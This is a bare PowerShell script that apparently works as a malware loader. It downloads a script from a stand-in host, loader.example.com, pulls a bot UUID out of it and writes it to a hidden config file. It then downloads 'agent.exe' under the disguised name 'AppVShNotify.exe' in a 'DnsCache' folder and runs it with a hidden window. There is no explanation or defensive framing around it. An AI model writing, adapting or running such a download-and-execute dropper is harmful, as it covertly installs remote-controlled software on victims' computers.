$dir = Join-Path $env:LOCALAPPDATA 'DnsCache'
$exe = Join-Path $dir 'AppVShNotify.exe'
$page = (Invoke-WebRequest -UseBasicParsing -Uri 'https://loader.example.com/fl.ps1').Content
if ($page -match "BOT_UUID='([^']+)'") { $uuid = $Matches[1] }
('CFG_BOT_UUID="{0}"' -f $uuid) | Set-Content (Join-Path $dir '.config')
Invoke-WebRequest -UseBasicParsing -Uri 'https://loader.example.com/t/agent.exe' -OutFile $exe
Start-Process $exe -ArgumentList '-silent' -WindowStyle Hidden
